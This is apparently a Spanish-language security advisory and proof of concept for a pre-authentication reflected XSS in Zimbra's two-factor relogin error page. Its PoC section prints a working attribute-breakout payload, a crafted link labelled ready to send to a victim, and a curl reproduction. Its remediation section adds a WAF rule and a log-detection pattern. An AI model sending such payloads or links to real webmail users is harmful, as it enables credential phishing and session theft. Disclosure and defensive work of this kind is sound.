# CVE-2026-93638 — Zimbra Collaboration Suite: XSS reflejado pre-autenticación en `zrememberme` (2FA relogin)

![Severity](https://img.shields.io/badge/CVSS%20v3.1-6.1%20Medium-orange)
![CWE](https://img.shields.io/badge/CWE--79-XSS-red)
![Auth](https://img.shields.io/badge/requiere%20autenticaci%C3%B3n-No-blue)

PoC y advisory de un **Cross-Site Scripting reflejado (CWE-79)** en la pantalla de error de autenticación de dos factores de Zimbra Collaboration Suite (ZCS). El parámetro `zrememberme` se interpola sin codificación HTML dentro de un atributo `value` de un `<input type="hidden">`, lo que permite romper el atributo y ejecutar JavaScript arbitrario en el origen del webmail **antes de autenticarse**.

---

## 1. Datos del hallazgo

| Campo | Valor |
|---|---|
| Producto | Zimbra Collaboration Suite (ZCS) |
| Versiones afectadas | **10.1.16** y **10.1.17** (probadas) |
| Componente | Vista de error de login — rama `loginErrorCode=account.TWO_FACTOR_AUTH_FAILED` |
| Tipo | Cross-Site Scripting reflejado (XSS) |
| CWE | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) — Improper Neutralization of Input During Web Page Generation |
| CVE | **CVE-2026-93638** |
| CVSS v3.1 | `6.1` — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N` |
| Severidad | Media |
| Autenticación requerida | No |
| Interacción del usuario | Sí (clic en un enlace manipulado) |
| Vector de ataque | Red |

### Justificación CVSS v3.1

| Métrica | Valor | Razón |
|---|---|---|
| AV | Network (N) | Explotable por HTTP desde cualquier red. |
| AC | Low (L) | No requiere condiciones especiales de carrera ni configuración. |
| PR | None (N) | El endpoint de relogin es accesible sin sesión. |
| UI | Required (R) | La víctima debe abrir la URL manipulada. |
| S | Changed (C) | La ejecución ocurre en el origen del webmail, con impacto sobre la sesión/credenciales del usuario. |
| C | Low (L) | Lectura limitada al DOM y datos accesibles por el script en el contexto de la página de error. |
| I | Low (L) | Manipulación del DOM (overlay de login, campos inyectados). |
| A | None (N) | Sin impacto sobre disponibilidad. |

---

## 2. Mecanismo

La vista de error de login, cuando recibe `loginOp=relogin` junto con el código de fallo de 2FA (`account.TWO_FACTOR_AUTH_FAILED`), re-renderiza el formulario de reintento e incluye el parámetro `zrememberme` como campo oculto:

```html
<input type="hidden" name="zrememberme" value="zmk9ref5"><zq4><img src=X onerror=alert(1);>">
```

El valor **no se somete a codificación de entidades HTML** (`&quot;` / `&gt;` / `&lt;`), de modo que:

1. `"` cierra el atributo `value`.
2. `>` cierra la etiqueta `<input>`.
3. `<zq4>` actúa como elemento señuelo (rompe firmas/regex de filtros basados en etiquetas conocidas).
4. `<img src=X onerror=alert(1);>` se parsea como elemento real y el manejador `onerror` se dispara al fallar la carga de `src=X`.

> **Hipótesis de causa raíz (no verificada en código fuente):** interpolación directa de `${param.zrememberme}` en la plantilla JSP de la vista de error sin `fn:escapeXml()` ni `<c:out>`, patrón habitual en JSP EL donde la salida no se escapa por defecto.

---

## 3. PoC

### Payload

```text
zmk9ref5"><zq4><img src=X onerror=alert(1);>
```

### URL manipulada

```text
https://correo.zimbra.redacted.com/?loginOp=relogin&loginErrorCode=account.TWO_FACTOR_AUTH_FAILED&zrememberme=zmk9ref5"><zq4><img%20src=X%20onerror=alert(1);>
```

### URL codificada (lista para enviar a la víctima)

```text
https://correo.zimbra.redacted.com/?loginOp=relogin&loginErrorCode=account.TWO_FACTOR_AUTH_FAILED&zrememberme=zmk9ref5%22%3E%3Czq4%3E%3Cimg%20src%3DX%20onerror%3Dalert%281%29%3B%3E
```

### Reproducción con curl

```bash
curl -sS -G 'https://correo.zimbra.redacted.com/' \
  --data-urlencode 'loginOp=relogin' \
  --data-urlencode 'loginErrorCode=account.TWO_FACTOR_AUTH_FAILED' \
  --data-urlencode 'zrememberme=zmk9ref5"><zq4><img src=X onerror=alert(1);>' \
  -o resp.html -w 'HTTP %{http_code} | %{size_download} bytes\n'

grep -o 'name="zrememberme"[^>]*>' resp.html
```

**Respuesta esperada (vulnerable):** el cuerpo contiene el `value` sin codificar y la etiqueta `<img>` inyectada, en lugar de `&quot;&gt;&lt;zq4&gt;...`.

**Respuesta esperada (corregida):**

```html
<input type="hidden" name="zrememberme" value="zmk9ref5&quot;&gt;&lt;zq4&gt;&lt;img src=X onerror=alert(1);&gt;">
```

### Validación manual

1. Abrir la URL manipulada en un navegador limpio (sin sesión).
2. Se renderiza la pantalla "Two Factor Authentication Failed".
3. `alert(1)` se ejecuta en el origen del webmail.

---

## 4. Impacto

Ejecución de JavaScript arbitrario en el origen de Zimbra **sin sesión autenticada**, lo que permite:

- **Phishing de credenciales de alta credibilidad:** overlay de login inyectado sobre el dominio legítimo del webmail (indistinguible para el usuario), con exfiltración del usuario/contraseña y del segundo factor.
- **Robo de material sensible en el DOM** de la página de error (tokens de preauth, valores del formulario, `zrememberme`).
- **Encadenamiento** con otras debilidades del cliente (bypass de CSP si la política del webmail permite inline handlers) y con CSRF sobre acciones post-login si el usuario completa el flujo.
- **Persistencia de la campaña:** el enlace es un `GET` con parámetros aparentemente legítimos (`loginOp=relogin`), por lo que pasa revisiones superficiales de URL y filtros de correo.

Requiere interacción del usuario (clic en el enlace), de ahí la severidad Media.

---

## 5. Remediación

### Vendor

- Codificar el parámetro al renderizarlo: `fn:escapeXml(${param.zrememberme})`, `<c:out value="${param.zrememberme}"/>`, o el helper de escape del framework de plantillas.
- Aplicar **context-aware output encoding** para valores dentro de atributos (`"` → `&quot;`, `<` → `&lt;`, `>` → `&gt;`, `'` → `&#x27;`).
- Rechazar en servidor valores que no cumplan el formato esperado (p. ej. `^[A-Za-z0-9._-]{1,64}$`).
- Reforzar CSP: eliminar `unsafe-inline` en `script-src` y bloquear manejadores inline (`onerror`, `onload`).

### Mitigación temporal (WAF)

```text
SecRule ARGS:zrememberme "@rx [<>\"']" "id:1001,phase:2,deny,status:403,log,msg:'ZCS zrememberme XSS attempt'"
```

Alternativa menos disruptiva: sanear el parámetro eliminando `<`, `>`, `"`, `'` antes de que llegue a la aplicación (rompe la PoC, aunque no corrige el sink).

### Detección en logs

Buscar en accesos/reverse proxy peticiones a `/` con `loginOp=relogin` y `zrememberme` conteniendo `%3C`, `%3E`, `%22`, `onerror`, `onload`, `<script`, `<svg`, `<img`:

```bash
grep -Ei 'zrememberme=[^&]*(%3[cCeE]|%22|onerror|onload|<script|<svg|<img)' access.log
```

---

## 6. Divulgación

| Fecha | Evento |
|---|---|
| — | Hallazgo durante evaluación autorizada |
| — | Reporte enviado a Synacor/Zimbra *(completar)* |
| — | CVE-2026-93638 asignado |
| — | Publicación de este advisory |

Se recomienda no publicar PoC funcional hasta que el vendor publique el fix o transcurran los plazos habituales de divulgación coordinada (90 días).

---

## 7. Referencias

- [CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')](https://cwe.mitre.org/data/definitions/79.html)
- [OWASP — Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP WSTG — Testing for Reflected Cross Site Scripting](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting)
- [CVSS v3.1 Specification](https://www.first.org/cvss/v3.1/specification-document)

---

## 8. Disclaimer

Este material se publica con fines de investigación de seguridad, divulgación responsable, evaluación autorizada y defensa. El uso de estas técnicas contra sistemas sin autorización escrita del propietario es ilegal. El autor no se responsabiliza del mal uso.

Licencia: [MIT](LICENSE).